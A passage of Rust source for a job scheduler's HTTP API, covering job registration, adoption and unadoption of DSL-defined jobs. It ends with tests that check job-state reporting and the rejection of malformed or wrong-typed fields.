    // Reject an unknown IANA zone at the request that introduced it (issue
    // #426). The loader would fail the resulting trigger closed anyway, but a
    // registration that can never fire should not report success — a runner
    // that registers `Europe/Berln` at boot must find out at boot.
    if let Err(e) = croniq_scheduler::input::check_timezone(req.timezone.as_deref()) {
        tracing::warn!(
            job_key = %croniq_scheduler::input::shown(&req.job_key),
            reason = %e,
            "job registration rejected: invalid timezone"
        );
        return Err(JobError::Invalid(e));
    }

    // The same for a schedule the loader cannot build (issue #1004). Register
    // stored it with a `2xx` and `registered_no_schedule` in the body, which a
    // client checking the status code alone read as "scheduled": a plain cron
    // line (`0 2 * * *`) left a nightly job silently unscheduled. Checked
    // before DSL precedence, like the timezone: a malformed request is one
    // whoever owns the key.
    if let Err(e) = croniq_scheduler::input::check_schedule(Some(&req.schedule)) {
        tracing::warn!(
            job_key = %croniq_scheduler::input::shown(&req.job_key),
            reason = %e,
            "job registration rejected: invalid schedule"
        );
        return Err(JobError::Invalid(e));
    }

    // `POST /v1/jobs` and `PUT /v1/jobs/{key}` have refused a malformed
    // `timeout` since #559; register stored it, and the job's every fire ran
    // under a bound the runner could not parse (P-4).
    let timeout = validated_timeout(req.timeout.as_deref())?;

    // DSL precedence — check the in-memory Croniqfile map, not the store,
    // since DSL entries are not persisted.
    if is_dsl_managed(&state, &req.job_key).await {
        return Ok((
            StatusCode::OK,
            Json(RegisterJobResponse {
                job_key: req.job_key.clone(),
                trigger_id: crate::loader::dsl_trigger_id(&req.job_key),
                status: "skipped_dsl_precedence".into(),
            }),
        ));
    }

    let existing_job = store
        .get_job_definition(&req.job_key)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
    let existing_triggers = store
        .list_triggers(Some(&req.job_key))
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    // Create or patch the job definition. `RegisterJobRequest` carries no
    // metadata field on purpose: registration must not be able to seed the
    // reserved `__` namespace (see `handle_create`).
    let job_def = match existing_job {
        Some(mut job) => {
            if req.description.is_some() {
                job.description = req.description.clone();
            }
            if req.runner_id.is_some() {
                job.assigned_runner_id = req.runner_id.clone();
            }
            if timeout.is_some() {
                job.timeout = timeout;
            }
            if req.max_retries.is_some() {
                job.max_retries = req.max_retries;
            }
            if req.dead_letter_enabled.is_some() {
                job.dead_letter_enabled = req.dead_letter_enabled;
            }
            if req.dead_letter_retention.is_some() {
                job.dead_letter_retention = req.dead_letter_retention.clone();
            }
            if req.dead_letter_operator_hint.is_some() {
                job.dead_letter_operator_hint = req.dead_letter_operator_hint.clone();
            }
            if req.dead_letter_replay_max_age.is_some() {
                job.dead_letter_replay_max_age = req.dead_letter_replay_max_age.clone();
            }
            job.updated_at = now;
            job
        }
        None => JobDefinition {
            job_key: req.job_key.clone(),
            description: req.description.clone(),
            assigned_runner_id: req.runner_id.clone(),
            is_active: true,
            metadata: std::collections::HashMap::new(),
            created_at: now,
            updated_at: now,
            timeout,
            max_retries: req.max_retries,
            dead_letter_enabled: req.dead_letter_enabled,
            dead_letter_retention: req.dead_letter_retention.clone(),
            dead_letter_operator_hint: req.dead_letter_operator_hint.clone(),
            dead_letter_replay_max_age: req.dead_letter_replay_max_age.clone(),
            tags: Vec::new(),
        },
    };
    store
        .create_job_definition(&job_def)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    // Create or patch the trigger definition, by the same rule.
    let trigger_def = match existing_triggers.first() {
        Some(existing) => {
            let mut t = existing.clone();
            t.cron_expression = Some(req.schedule.clone());
            // Omitted keeps the stored value; `""` is the API's "unset" and
            // clears it — stored as `None`, never as `Some("")`, which the
            // loader cannot parse (review 2026-12-15).
            if req.timezone.is_some() {
                t.timezone = unset_if_empty(req.timezone.clone());
            }
            if req.calendar.is_some() {
                t.calendar = unset_if_empty(req.calendar.clone());
            }
            t.updated_at = now;
            t
        }
        None => TriggerDefinition {
            trigger_id: Uuid::new_v4().to_string(),
            job_key: req.job_key.clone(),
            cron_expression: Some(req.schedule.clone()),
            timezone: unset_if_empty(req.timezone.clone()),
            calendar: unset_if_empty(req.calendar.clone()),
            window: None,
            not_before: None,
            not_after: None,
            enabled: true,
            // "api" so the schedule is editable via PUT /v1/schedules — the
            // register endpoint is just an upsert convenience and the result
            // should look identical to a POST /v1/schedules row, not a
            // separate read-only kind.
            managed_by: "api".into(),
            created_at: now,
            updated_at: now,
        },
    };
    let trigger_id = trigger_def.trigger_id.clone();
    store
        .create_trigger(&trigger_def)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    // Push to live scheduler. The calendar gate is resolved and attached
    // here (issue #393); an unresolvable reference fails closed (paused
    // trigger + config_error fault) under `strict_calendars`. Register stays
    // lenient (no 400): it's a runner-bootstrap upsert where the referenced
    // calendar may be created moments later — the fault surfaces the gap.
    let status = if let Some(ref tx) = state.scheduler_tx {
        if !job_def.is_active || !trigger_def.enabled {
            // Switched off by an operator: the registration lands in the
            // store and the job stays out of the scheduler (P-4).
            crate::api::job_sync::remove_job(&state, &trigger_def.job_key);
            state.set_config_fault(&trigger_def.job_key, None);
            "registered_inactive"
        } else {
            let resolved = state.resolved_calendars().await;
            if let Some(built) = trigger_from_definition(&trigger_def, &resolved, now) {
                let job_config = job_config_from_definition(&trigger_def, Some(&job_def));
                let _ = tx.send(SchedulerCommand::AddJob {
                    job: Box::new(job_config),
                    trigger: Box::new(built.trigger),
                });
                let faulted = built.config_fault.is_some();
                state.set_config_fault(&trigger_def.job_key, built.config_fault);
                if faulted {
                    "registered_calendar_fault"
                } else {
                    "registered"
                }
            } else {
                // Unreachable since `check_schedule` above runs the same
                // parser the loader does (issue #1004). Kept as a status
                // rather than a panic so a future divergence between the two
                // stays visible to the caller instead of crashing the request.
                "registered_no_schedule"
            }
        }
    } else {
        "registered_no_scheduler"
    };

    let code = if existing_triggers.is_empty() {
        StatusCode::CREATED
    } else {
        StatusCode::OK
    };
    Ok((
        code,
        Json(RegisterJobResponse {
            job_key: req.job_key,
            trigger_id,
            status: status.into(),
        }),
    ))
}

// ─── Adoption ─────────────────────────────────────────────────────────────────

#[derive(Serialize)]
pub struct JobAdoptResponse {
    pub job: JobDefinition,
    pub trigger: TriggerDefinition,
    pub dsl_key: String,
}

/// `POST /v1/jobs/{job_key}/adopt` — copy a DSL-managed job (and its trigger)
/// into the API store with `managed_by="api"` and a fresh trigger UUID, then
/// record the adoption so the loader skips the DSL key on subsequent reloads.
///
/// Requires `policy { dsl_adopt_on_mutate true }` in the Croniqfile. Mirrors
/// [`crate::api::calendars::handle_adopt`] with the extra step of also
/// pushing the new trigger to the live scheduler so the job keeps firing
/// without waiting for a reload.
pub async fn handle_adopt(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<(StatusCode, Json<JobAdoptResponse>), (StatusCode, Json<serde_json::Value>)> {
    if !ctx.has_scope(Scope::JOBS_WRITE) {
        return Err((
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({
                "error": "forbidden",
                "message": format!("missing scope: {}", Scope::JOBS_WRITE),
            })),
        ));
    }
    if !state
        .policy_dsl_adopt_on_mutate
        .load(std::sync::atomic::Ordering::Relaxed)
    {
        return Err((
            StatusCode::CONFLICT,
            Json(serde_json::json!({
                "error": "adoption_disabled",
                "message": "DSL adoption is disabled — set `policy { dsl_adopt_on_mutate true }` in the Croniqfile to enable",
            })),
        ));
    }

    let cfg = {
        let dsl = state.dsl_jobs.as_ref().ok_or((
            StatusCode::SERVICE_UNAVAILABLE,
            Json(serde_json::json!({"error": "no_dsl_state", "message": "DSL job state unavailable"})),
        ))?;
        let guard = dsl.read().await;
        match guard.iter().find(|j| j.key == job_key) {
            Some(c) => c.clone(),
            None => {
                return Err((
                    StatusCode::NOT_FOUND,
                    Json(serde_json::json!({
                        "error": "not_found",
                        "message": format!("DSL job '{job_key}' not found"),
                    })),
                ));
            }
        }
    };

    let store = state.store.as_ref().ok_or((
        StatusCode::SERVICE_UNAVAILABLE,
        Json(serde_json::json!({"error": "no_store", "message": "store unavailable"})),
    ))?;

    let now = Utc::now();
    let job_def = synth_job_def_from_dsl(&cfg, now);
    store
        .create_job_definition(&job_def)
        .map_err(|e| store_failure("failed to persist adopted job", e))?;

    // Trigger gets a real UUID and managed_by="api"; everything else mirrors
    // the synthetic trigger the loader builds from the same JobConfig.
    let trigger_def = TriggerDefinition {
        trigger_id: Uuid::new_v4().to_string(),
        job_key: cfg.key.clone(),
        // Canonical, re-parseable DSL line (see `synth_trigger_def_from_dsl`) —
        // `schedule_summary` doesn't round-trip for weekday/monthly schedules,
        // so an adopted non-interval job would vanish on the next reload.
        cron_expression: Some(cfg.schedule.to_dsl()),
        timezone: cfg.timezone.clone(),
        calendar: cfg.calendar.clone(),
        window: cfg.window.clone(),
        not_before: cfg.not_before.as_deref().and_then(|s| {
            chrono::DateTime::parse_from_rfc3339(s)
                .ok()
                .map(|d| d.with_timezone(&Utc))
        }),
        not_after: cfg.not_after.as_deref().and_then(|s| {
            chrono::DateTime::parse_from_rfc3339(s)
                .ok()
                .map(|d| d.with_timezone(&Utc))
        }),
        enabled: !matches!(
            cfg.schedule,
            croniq_config::schedule::CompiledSchedule::Disabled
        ),
        managed_by: "api".into(),
        created_at: now,
        updated_at: now,
    };
    store
        .create_trigger(&trigger_def)
        .map_err(|e| store_failure("failed to persist adopted trigger", e))?;

    store
        .insert_adoption(&DslAdoption {
            resource_type: "job".into(),
            resource_key: cfg.key.clone(),
            adopted_at: now,
            adopted_by: Some(ctx.caller_id.clone()),
        })
        .map_err(|e| store_failure("failed to record adoption", e))?;

    // Drop the DSL entry from the in-memory snapshot so the API list stops
    // double-counting until the next reload re-emits a filtered set.
    if let Some(dsl) = state.dsl_jobs.as_ref() {
        let mut guard = dsl.write().await;
        guard.retain(|j| j.key != cfg.key);
    }

    // Push the freshly-API-managed trigger to the running scheduler so the
    // job keeps firing without waiting for a reload. The DSL trigger keyed
    // by the same job_key gets replaced inside the scheduler. Resolving the
    // calendar here restores the gate the job had as a DSL trigger — before
    // #393 adoption silently dropped it (the union resolver finds the
    // calendar whether it is still DSL-defined or was itself adopted).
    if let Some(ref tx) = state.scheduler_tx {
        let resolved = state.resolved_calendars().await;
        if let Some(built) = trigger_from_definition(&trigger_def, &resolved, now) {
            let job_config = job_config_from_definition(&trigger_def, Some(&job_def));
            let _ = tx.send(SchedulerCommand::AddJob {
                job: Box::new(job_config),
                trigger: Box::new(built.trigger),
            });
            state.set_config_fault(&trigger_def.job_key, built.config_fault);
        }
    }

    Ok((
        StatusCode::OK,
        Json(JobAdoptResponse {
            job: job_def,
            trigger: trigger_def,
            dsl_key: cfg.key,
        }),
    ))
}

/// `POST /v1/jobs/{job_key}/unadopt` — remove the API copy plus the
/// `dsl_adoptions` row so the next reload reinstates the DSL definition.
/// Looks up triggers by `job_key`; deletes any API-managed ones.
pub async fn handle_unadopt(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<StatusCode, (StatusCode, Json<serde_json::Value>)> {
    if !ctx.has_scope(Scope::JOBS_WRITE) {
        return Err((
            StatusCode::FORBIDDEN,
            Json(serde_json::json!({
                "error": "forbidden",
                "message": format!("missing scope: {}", Scope::JOBS_WRITE),
            })),
        ));
    }
    let store = state.store.as_ref().ok_or((
        StatusCode::SERVICE_UNAVAILABLE,
        Json(serde_json::json!({"error": "no_store", "message": "store unavailable"})),
    ))?;

    let was_adopted = store
        .is_adopted("job", &job_key)
        .map_err(|e| store_failure("adoption lookup failed", e))?;
    if !was_adopted {
        return Err((
            StatusCode::CONFLICT,
            Json(serde_json::json!({
                "error": "not_adopted",
                "message": format!("job '{job_key}' was not adopted from DSL — use DELETE for API-only jobs"),
            })),
        ));
    }

    let _ = ctx;

    // Delete any API-managed triggers belonging to this job. There may be
    // more than one if the user added schedules after adoption — drop them
    // all so the DSL trigger gets a clean slate on next reload.
    let triggers = store
        .list_triggers(Some(&job_key))
        .map_err(|e| store_failure("failed to list triggers", e))?;
    for t in &triggers {
        if t.managed_by == "api" {
            store.delete_trigger(&t.trigger_id).map_err(|e| {
                store_failure(&format!("failed to delete trigger {}", t.trigger_id), e)
            })?;
        }
    }
    // Also drop the API job definition so the DSL one isn't shadowed.
    let _ = store.delete_job_definition(&job_key);

    store
        .delete_adoption("job", &job_key)
        .map_err(|e| store_failure("failed to clear adoption", e))?;

    // Tell the live scheduler to drop the job now — the DSL trigger comes
    // back on next reload (file change or admin endpoint).
    if let Some(ref tx) = state.scheduler_tx {
        let _ = tx.send(SchedulerCommand::RemoveJob {
            job_key: job_key.clone(),
        });
    }

    Ok(StatusCode::NO_CONTENT)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::api::{ServerState, server_router};
    use crate::store::{DynStore, sqlite_store};
    use axum::body::Body;
    use axum::http::Request;
    use croniq_config::compile::JobConfig;
    use croniq_runner::AppState;
    use croniq_store::sqlite::SqliteStore;
    use http_body_util::BodyExt;
    use tokio::sync::{RwLock, mpsc};
    use tower::util::ServiceExt;

    fn make_store() -> DynStore {
        sqlite_store(SqliteStore::in_memory().unwrap())
    }

    fn dsl_job(key: &str) -> JobConfig {
        crate::loader::load_str(&format!("job {key} {{ every 5 minutes }}"))
            .unwrap()
            .runtime
            .jobs
            .pop()
            .unwrap()
    }

    fn make_state(dsl: Vec<JobConfig>, store: DynStore) -> Arc<ServerState> {
        let runner = AppState::new();
        let (tx, _rx) = mpsc::unbounded_channel();
        let mut state =
            ServerState::with_auth(runner, tx, Some(crate::api::test_auth::jwt()), Some(store));
        {
            let s = Arc::get_mut(&mut state).unwrap();
            s.dsl_jobs = Some(Arc::new(RwLock::new(dsl)));
        }
        state
    }

    async fn body_json(app: axum::Router, method: &str, uri: &str) -> (u16, serde_json::Value) {
        let resp = app
            .oneshot(
                Request::builder()
                    .header("authorization", crate::api::test_auth::admin_bearer())
                    .method(method)
                    .uri(uri)
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        let status = resp.status().as_u16();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let json = serde_json::from_slice(&bytes).unwrap_or(serde_json::Value::Null);
        (status, json)
    }

    async fn status_of(app: axum::Router, method: &str, uri: &str) -> u16 {
        app.oneshot(
            Request::builder()
                .header("authorization", crate::api::test_auth::admin_bearer())
                .method(method)
                .uri(uri)
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap()
        .status()
        .as_u16()
    }

    #[tokio::test]
    async fn list_jobs_unions_dsl_with_store() {
        let store = make_store();
        // One API-registered job in the store
        store
            .create_job_definition(&JobDefinition {
                job_key: "api:job".into(),
                description: None,
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: Utc::now(),
                updated_at: Utc::now(),
                timeout: None,
                max_retries: None,
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec![],
            })
            .unwrap();

        let state = make_state(vec![dsl_job("dsl:only")], store);
        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs").await;

        assert_eq!(status, 200);
        let arr = body.as_array().unwrap();
        assert_eq!(arr.len(), 2);
        let keys: Vec<&str> = arr.iter().map(|j| j["job_key"].as_str().unwrap()).collect();
        assert!(keys.contains(&"api:job"));
        assert!(keys.contains(&"dsl:only"));
    }

    #[tokio::test]
    async fn job_states_surfaces_config_error() {
        use croniq_store::models::{JobState, JobStatus};
        let store = make_store();
        store
            .upsert_job_state(&JobState {
                job_key: "ops:tick".into(),
                next_fire_at: None,
                last_fired_at: None,
                fire_count: 0,
                status: JobStatus::Paused,
                updated_at: Utc::now(),
            })
            .unwrap();
        let state = make_state(vec![], store);
        state
            .config_faults
            .write()
            .unwrap()
            .insert("ops:tick".into(), "calendar 'biz' failed to compile".into());

        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        assert_eq!(status, 200);
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "ops:tick")
            .expect("job_states row present");
        assert!(
            row["config_error"]
                .as_str()
                .unwrap()
                .contains("failed to compile")
        );
    }

    // ─── suppressed_by: calendar-gated waiting state (#391) ───

    use std::collections::HashMap;

    /// Triggers whose calendar matches only a long-past date — the gate is
    /// deterministically closed "now", regardless of when the test runs.
    fn gated_trigger_map() -> HashMap<String, croniq_scheduler::trigger::Trigger> {
        crate::loader::load_str(
            r#"
            calendar oneoff { include annual 2020-01-01 }
            job ops:tick { every 1 minutes { calendar oneoff } }
            job plain:job { every 5 minutes }
            "#,
        )
        .unwrap()
        .triggers
    }

    fn make_state_with_triggers(
        store: DynStore,
        triggers: HashMap<String, croniq_scheduler::trigger::Trigger>,
    ) -> Arc<ServerState> {
        let mut state = make_state(vec![], store);
        {
            let s = Arc::get_mut(&mut state).unwrap();
            s.triggers = Some(Arc::new(RwLock::new(triggers)));
        }
        state
    }

    fn seed_active_state(store: &DynStore, key: &str, next_fire_at: chrono::DateTime<Utc>) {
        use croniq_store::models::{JobState, JobStatus};
        store
            .upsert_job_state(&JobState {
                job_key: key.into(),
                next_fire_at: Some(next_fire_at),
                last_fired_at: None,
                fire_count: 3,
                status: JobStatus::Active,
                updated_at: Utc::now(),
            })
            .unwrap();
    }

    #[tokio::test]
    async fn job_states_flags_calendar_suppressed_job() {
        let store = make_store();
        seed_active_state(&store, "ops:tick", Utc::now() + chrono::Duration::hours(1));
        let state = make_state_with_triggers(store, gated_trigger_map());

        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        assert_eq!(status, 200);
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "ops:tick")
            .expect("job_states row present");
        assert_eq!(row["overdue"], false);
        assert_eq!(row["suppressed_by"], "calendar 'oneoff'");
    }

    #[tokio::test]
    async fn job_states_does_not_flag_a_fire_only_just_due() {
        // Every job is briefly past due before the one-second scheduler tick
        // takes its fire; the dashboard re-reads the schedule right then.
        let store = make_store();
        seed_active_state(
            &store,
            "ops:tick",
            Utc::now() - chrono::Duration::seconds(2),
        );
        let state = make_state_with_triggers(store, gated_trigger_map());

        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        assert_eq!(status, 200);
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "ops:tick")
            .expect("job_states row present");
        assert_eq!(row["overdue"], false);
    }

    #[tokio::test]
    async fn job_states_overdue_wins_over_suppression() {
        // A genuinely stalled scheduler (past next_fire_at) must still read
        // as overdue — never as calmly waiting — even while the gate is
        // closed (#250 signal keeps priority).
        let store = make_store();
        seed_active_state(&store, "ops:tick", Utc::now() - chrono::Duration::hours(1));
        let state = make_state_with_triggers(store, gated_trigger_map());

        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        assert_eq!(status, 200);
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "ops:tick")
            .expect("job_states row present")
            .as_object()
            .unwrap();
        assert_eq!(row["overdue"], true);
        assert!(row.get("suppressed_by").is_none(), "serde must skip None");
    }

    #[tokio::test]
    async fn job_states_omits_suppressed_by_without_gate_or_snapshot() {
        // Job without a calendar/window gate → absent.
        let store = make_store();
        seed_active_state(&store, "plain:job", Utc::now() + chrono::Duration::hours(1));
        let state = make_state_with_triggers(store, gated_trigger_map());
        let (_, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "plain:job")
            .unwrap()
            .as_object()
            .unwrap();
        assert!(row.get("suppressed_by").is_none());

        // No trigger snapshot at all (store-only mode) → absent.
        let store = make_store();
        seed_active_state(&store, "ops:tick", Utc::now() + chrono::Duration::hours(1));
        let state = make_state(vec![], store);
        let (_, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "ops:tick")
            .unwrap()
            .as_object()
            .unwrap();
        assert!(row.get("suppressed_by").is_none());
    }

    // ─── a job the configuration switched off (#752) ───

    #[tokio::test]
    async fn job_states_reports_a_disabled_job_as_disabled_not_overdue() {
        // The row was written by the last fire of the schedule this job had
        // before the Croniqfile said `disabled`: status `active`, next fire a
        // day in the past and never advancing again. Read literally it is the
        // signature of a stalled scheduler; what it actually describes is a
        // job that was switched off on purpose.
        let store = make_store();
        seed_active_state(
            &store,
            "storage:copy",
            Utc::now() - chrono::Duration::days(1),
        );
        let triggers = crate::loader::load_str(r#"job storage:copy { disabled }"#)
            .unwrap()
            .triggers;
        let state = make_state_with_triggers(store, triggers);

        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/states").await;
        assert_eq!(status, 200);
        let row = body
            .as_array()
            .unwrap()
            .iter()
            .find(|r| r["job_key"] == "storage:copy")
            .expect("job_states row present")
            .as_object()
            .unwrap();
        assert_eq!(row["overdue"], false);
        assert_eq!(row["status"], "disabled");
        assert!(
            row["next_fire_at"].is_null(),
            "a disabled schedule has no next fire: {row:?}"
        );
        // The history it earned is still its own.
        assert_eq!(row["fire_count"], 3);
    }

    /// POST a JSON body and return (status, parsed body).
    async fn post_json(
        app: axum::Router,
        uri: &str,
        body: serde_json::Value,
    ) -> (u16, serde_json::Value) {
        let resp = app
            .oneshot(
                Request::builder()
                    .header("authorization", crate::api::test_auth::admin_bearer())
                    .method("POST")
                    .uri(uri)
                    .header("content-type", "application/json")
                    .body(Body::from(body.to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        let status = resp.status().as_u16();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let json = serde_json::from_slice(&bytes).unwrap_or(serde_json::Value::Null);
        (status, json)
    }

    async fn send_json(
        app: axum::Router,
        method: &str,
        uri: &str,
        body: serde_json::Value,
    ) -> (u16, serde_json::Value) {
        let resp = app
            .oneshot(
                Request::builder()
                    .header("authorization", crate::api::test_auth::admin_bearer())
                    .method(method)
                    .uri(uri)
                    .header("content-type", "application/json")
                    .body(Body::from(body.to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        let status = resp.status().as_u16();
        let bytes = resp.into_body().collect().await.unwrap().to_bytes();
        let json = serde_json::from_slice(&bytes).unwrap_or(serde_json::Value::Null);
        (status, json)
    }

    // --- malformed durations on the job write paths (issue #559) ---

    #[tokio::test]
    async fn create_job_with_malformed_timeout_returns_400() {
        // A bad timeout stored on a JOB is worse than one on a single trigger:
        // it silently mis-bounds every future fire of that job. DSL jobs are
        // checked at compile time; this closes the same gap for API-managed
        // ones.
        for bad in ["5min", "abc", "10 minutes"] {
            let store = make_store();
            let state = make_state(vec![], Arc::clone(&store));
            let (status, body) = send_json(
                server_router(state),
                "POST",
                "/v1/jobs",
                serde_json::json!({ "job_key": "api:job", "timeout": bad }),
            )
            .await;

            assert_eq!(status, 400, "{bad:?} must be rejected");
            assert_eq!(body["error"], "invalid_duration");
            assert_eq!(body["field"], "timeout");
            assert!(
                body["message"].as_str().unwrap_or_default().contains(bad),
                "message should name the offending value, got {:?}",
                body["message"]
            );
            assert!(
                store.get_job_definition("api:job").unwrap().is_none(),
                "a rejected create must not persist the job ({bad:?})"
            );
        }
    }

    #[tokio::test]
    async fn create_job_with_blank_timeout_stores_none() {
        // Issue #553 survives the new validation: blank is absent, not a 400.
        let store = make_store();
        let state = make_state(vec![], Arc::clone(&store));
        let (status, _) = send_json(
            server_router(state),
            "POST",
            "/v1/jobs",
            serde_json::json!({ "job_key": "api:job", "timeout": "  " }),
        )
        .await;

        assert_eq!(status, 201);
        assert_eq!(
            store
                .get_job_definition("api:job")
                .unwrap()
                .unwrap()
                .timeout,
            None
        );
    }

    #[tokio::test]
    async fn create_job_trims_a_valid_timeout() {
        let store = make_store();
        let state = make_state(vec![], Arc::clone(&store));
        let (status, _) = send_json(
            server_router(state),
            "POST",
            "/v1/jobs",
            serde_json::json!({ "job_key": "api:job", "timeout": "  2h  " }),
        )
        .await;

        assert_eq!(status, 201);
        assert_eq!(
            store
                .get_job_definition("api:job")
                .unwrap()
                .unwrap()
                .timeout,
            Some("2h".to_string())
        );
    }

    #[tokio::test]
    async fn update_job_with_malformed_timeout_returns_400_and_keeps_the_old_value() {
        let store = make_store();
        store
            .create_job_definition(&JobDefinition {
                job_key: "api:job".into(),
                description: None,
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: Utc::now(),
                updated_at: Utc::now(),
                timeout: Some("2h".into()),
                max_retries: None,
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec![],
            })
            .unwrap();

        let state = make_state(vec![], Arc::clone(&store));
        let (status, body) = send_json(
            server_router(state),
            "PUT",
            "/v1/jobs/api:job",
            serde_json::json!({ "timeout": "5min" }),
        )
        .await;

        assert_eq!(status, 400);
        assert_eq!(body["error"], "invalid_duration");
        assert_eq!(
            store
                .get_job_definition("api:job")
                .unwrap()
                .unwrap()
                .timeout,
            Some("2h".to_string()),
            "a rejected update must leave the stored timeout alone"
        );
    }

    #[tokio::test]
    async fn update_job_with_null_timeout_still_clears_it() {
        // Patch semantics predate #559 and must survive it: an explicit
        // `null` clears the field, it is not a malformed duration.
        let store = make_store();
        store
            .create_job_definition(&JobDefinition {
                job_key: "api:job".into(),
                description: None,
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: Utc::now(),
                updated_at: Utc::now(),
                timeout: Some("2h".into()),
                max_retries: None,
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec![],
            })
            .unwrap();

        let state = make_state(vec![], Arc::clone(&store));
        let (status, _) = send_json(
            server_router(state),
            "PUT",
            "/v1/jobs/api:job",
            serde_json::json!({ "timeout": serde_json::Value::Null }),
        )
        .await;

        assert_eq!(status, 200);
        assert_eq!(
            store
                .get_job_definition("api:job")
                .unwrap()
                .unwrap()
                .timeout,
            None
        );
    }

    // --- wrong-typed patch values on PUT /v1/jobs/{job_key} (issue #569) ---

    /// Seed a job with every patchable field populated, so a test can assert
    /// that a rejected patch left *all* of them alone.
    fn seed_full_job(store: &DynStore, job_key: &str) {
        store
            .create_job_definition(&JobDefinition {
                job_key: job_key.into(),
                description: Some("nightly rollup".into()),
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: Utc::now(),
                updated_at: Utc::now(),
                timeout: Some("2h".into()),
                max_retries: Some(3),
                dead_letter_enabled: Some(true),
                dead_letter_retention: Some("14d".into()),
                dead_letter_operator_hint: Some("page billing".into()),
                dead_letter_replay_max_age: Some("7d".into()),
                tags: vec!["ops".into(), "billing".into()],
            })
            .unwrap();
    }

    #[tokio::test]
    async fn update_job_with_wrong_typed_value_returns_400_and_keeps_the_stored_value() {
        // A wrong type used to read as `null` — the accessor returns `None`
        // either way — so `{"timeout": 42}` silently cleared the timeout. And
        // absence is not neutral: a cleared timeout inherits, a cleared
        // dead_letter_replay_max_age always allows replays. Reject instead.
        let cases: &[(&str, serde_json::Value)] = &[
            ("description", serde_json::json!(42)),
            ("timeout", serde_json::json!(42)),
            ("timeout", serde_json::json!(true)),
            ("max_retries", serde_json::json!("5")),
            ("max_retries", serde_json::json!(-1)),
            ("max_retries", serde_json::json!(1.5)),
            ("max_retries", serde_json::json!(true)),
            // u32::MAX + 1: refused rather than wrapped through an `as` cast.
            ("max_retries", serde_json::json!(4_294_967_296u64)),
            ("dead_letter_enabled", serde_json::json!("true")),
            ("dead_letter_enabled", serde_json::json!(1)),
            ("dead_letter_retention", serde_json::json!(14)),
            ("dead_letter_operator_hint", serde_json::json!([])),
            ("dead_letter_replay_max_age", serde_json::json!(7)),
            ("tags", serde_json::json!("ops")),
            ("tags", serde_json::json!({})),
            // An array with a non-string item: silently storing two of the
            // three tags the caller sent is the same defect in miniature.
            ("tags", serde_json::json!(["ops", 42, "billing"])),
        ];

        for (field, bad) in cases {
            let store = make_store();
            seed_full_job(&store, "api:job");
            let state = make_state(vec![], Arc::clone(&store));

            let mut patch = serde_json::Map::new();
            patch.insert((*field).to_string(), bad.clone());

            let (status, body) = send_json(
                server_router(state),
                "PUT",
                "/v1/jobs/api:job",
                serde_json::Value::Object(patch),
            )
            .await;

            assert_eq!(status, 400, "{field} = {bad} must be rejected");
            assert_eq!(body["error"], "invalid_type", "{field} = {bad}");
            assert_eq!(body["field"], *field, "{field} = {bad}");
            assert!(
                body["message"].as_str().unwrap_or_default().contains(field),
                "message should name the field, got {:?}",
                body["message"]
            );

            let stored = store.get_job_definition("api:job").unwrap().unwrap();
            assert_eq!(stored.description.as_deref(), Some("nightly rollup"));
            assert_eq!(stored.timeout.as_deref(), Some("2h"));
            assert_eq!(stored.max_retries, Some(3));
            assert_eq!(stored.dead_letter_enabled, Some(true));
            assert_eq!(stored.dead_letter_retention.as_deref(), Some("14d"));
            assert_eq!(
                stored.dead_letter_operator_hint.as_deref(),
                Some("page billing")
            );
            assert_eq!(stored.dead_letter_replay_max_age.as_deref(), Some("7d"));
            assert_eq!(stored.tags, vec!["ops".to_string(), "billing".to_string()]);
        }
    }

    #[tokio::test]
    async fn update_job_with_explicit_null_clears_every_patch_field() {
        // The counterpart of the test above: `null` is still the documented
        // clear signal on every field, including `tags`.
        let store = make_store();
        seed_full_job(&store, "api:job");
        let state = make_state(vec![], Arc::clone(&store));

        let (status, _) = send_json(
            server_router(state),
            "PUT",
            "/v1/jobs/api:job",
            serde_json::json!({
                "description": null,
                "timeout": null,
                "max_retries": null,
                "dead_letter_enabled": null,
                "dead_letter_retention": null,
